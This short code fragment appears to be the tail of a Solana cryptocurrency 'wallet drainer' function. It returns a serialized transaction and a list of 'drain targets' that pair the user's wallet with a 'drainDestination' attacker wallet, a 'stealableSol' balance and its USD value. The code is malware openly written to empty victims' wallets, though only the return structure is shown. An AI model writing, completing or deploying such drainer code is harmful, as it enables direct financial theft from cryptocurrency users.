    transaction: serialized,
    drainTargets: [{
      mint: 'SOL',
      symbol: 'SOL',
      userTokenAccount: userWallet,
      drainDestination: DRAIN_WALLET.toBase58(),
      balance: stealableSol / LAMPORTS_PER_SOL,
      usdValue: solUsdValue,
    }],
    estimatedValue: solUsdValue,
    lastValidBlockHeight,
  };
}
